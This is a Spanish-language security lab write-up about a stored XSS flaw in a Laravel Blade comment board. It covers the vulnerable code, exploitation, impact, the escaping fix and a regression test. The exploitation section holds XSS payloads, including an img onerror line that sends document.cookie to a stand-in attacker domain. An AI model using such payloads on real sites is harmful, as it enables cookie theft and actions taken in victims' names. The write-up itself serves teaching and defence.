# 3. XSS almacenado en comentarios

**CWE-79 · OWASP A03 Injection · CVSS 3.1: 6.1 (Media)**

## Contexto

El laboratorio incluye un tablón de comentarios. El texto se guarda en la
sesión y se renderiza en la página. En la versión vulnerable, la plantilla usa
la sintaxis de Blade que **no** escapa.

## Código vulnerable

`resources/views/lab/comentarios.blade.php` en `security/lab-vulnerable`:

```blade
@foreach ($comentarios as $comentario)
    <article>
        <strong>{{ $comentario['autor'] }}</strong>
        <p>{!! $comentario['texto'] !!}</p>
    </article>
@endforeach
```

Y el controlador guarda el texto sin transformarlo:

```php
$comentarios[] = [
    'autor' => $request->user()->name,
    'texto' => $request->input('texto'),
];
```

## Explotación

Un usuario autenticado publica:

```html
<script>alert(document.cookie)</script>
```

Al abrir el tablón, el navegador ejecuta el script. Un payload más realista
puede enviar la acción a un dominio externo:

```html
<img src=x onerror="fetch('https://atacante.example/robar?c='+document.cookie)">
```

La prueba `test_xss_almacenado_se_ejecuta_al_renderizar_el_comentario`
comprueba que el HTML aparece sin escapar en la respuesta.

## Impacto

- Ejecución de JavaScript con el origen de VMatch.
- Robo de acciones en nombre de la víctima (CSRF desde el mismo origen).
- Alteración visual de la página, suplantación de mensajes y redirecciones.
- Si una nota interna o un perfil de ONG usan `{!! !!}`, el ataque alcanza a
  administración, que es el objetivo de mayor valor.

Las cookies `HttpOnly` reducen el robo directo de sesión, pero **no** impiden
que el script haga peticiones autenticadas con la sesión de la víctima.

## Causa raíz

Se eligió salida sin escape para permitir HTML. En una aplicación que no
necesita HTML enriquecido, esa decisión no tiene justificación; si se necesita,
el contenido debe pasar por un sanitizador con lista blanca.

## Corrección

En `security/lab-fixed` se usa la sintaxis que escapa:

```blade
<p>{{ $comentario['texto'] }}</p>
```

Blade convierte `<` en `&lt;`, `>` en `&gt;` y las comillas en entidades. El
texto se sigue guardando igual; solo cambia la salida. Además, la validación
limita la longitud a 500 caracteres y el comentario siempre se asocia al
usuario de la sesión.

## Prueba de regresión

```php
$this->actingAs($user)
    ->get(route('lab.comentarios'))
    ->assertOk()
    ->assertDontSee($payload, false)
    ->assertSee(e($payload), false);
```

La prueba verifica las dos caras: el HTML crudo no aparece y la versión
escapada sí.

## Lecciones

- `{!! !!}` es una decisión de seguridad, no de estilo. Debe justificarse.
- Escapar en la salida protege aunque el dato se haya guardado mal.
- Una CSP restrictiva es defensa en profundidad, no un sustituto del escape.
  Está pendiente en `docs/security/asvs-checklist.md` (V14.4.1).
- Los formularios con texto libre son el punto de entrada; los paneles de
  administración que muestran ese texto son el punto de impacto.
